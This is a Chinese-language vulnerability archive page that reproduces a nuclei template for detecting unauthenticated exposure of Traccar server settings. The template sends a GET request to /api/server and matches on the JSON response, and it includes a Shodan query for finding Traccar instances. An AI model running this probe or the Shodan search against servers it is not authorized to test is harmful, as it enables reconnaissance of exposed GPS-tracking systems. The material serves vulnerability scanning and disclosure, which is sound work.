---
title: 'traccar-settings-disclosure: Traccar Server Settings - Disclosure'
cve: ''
severity: 低危
type: ''
vendor: traccar
product: Traccar
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/traccar-settings-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/d0qqxHrXvcNDDKooiRcsWnlyGHjW9bR0ThFgMTRnSafNgBHN_OHRfEh2gE5LfOBs9Hfw-CTZAtag08-_ywpZ8jdWvY9OjR4
references:
- https://github.com/traccar/traccar/issues/5710
- https://www.sentinelone.com/vulnerability-database/cve-2025-61666/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://cve.imfht.com/poc_detail/107f6706ee0b9f8234dc08aaf9f875469e53c71a
- https://horizon3.ai/attack-research/disclosures/traccar-5-remote-code-execution-vulnerabilities/
---

# traccar-settings-disclosure: Traccar Server Settings - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d0qqxHrXvcNDDKooiRcsWnlyGHjW9bR0ThFgMTRnSafNgBHN_OHRfEh2gE5LfOBs9Hfw-CTZAtag08-_ywpZ8jdWvY9OjR4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Traccar
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Traccar exposes server settings at the /api/server endpoint without authentication.

## PoC

```yaml
id: traccar-settings-disclosure

info:
  name: Traccar Server Settings - Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    Traccar exposes server settings at the /api/server endpoint without authentication.
  reference:
    - https://www.traccar.org/api-reference/
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Traccar"
  tags: traccar,disclosure,unauth,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/server"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"version":'
          - '"forceSettings":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200
# digest: 490a004630440220764f363cee24167b2848e0464072d69373cbfd9e77a12757a23615358339f3ee0220057d2206d491e3fd27098d93d375baf6c5174ef9de4b0aa27924f939fae75195:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_traccar-settings-disclosure-traccar-server-settings-disclosure.yaml`](../../pocs/2025/2025_traccar-settings-disclosure-traccar-server-settings-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/traccar-settings-disclosure.yaml
- https://github.com/traccar/traccar/issues/5710
- https://www.sentinelone.com/vulnerability-database/cve-2025-61666/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.2
- https://cve.imfht.com/poc_detail/107f6706ee0b9f8234dc08aaf9f875469e53c71a
- https://horizon3.ai/attack-research/disclosures/traccar-5-remote-code-execution-vulnerabilities/
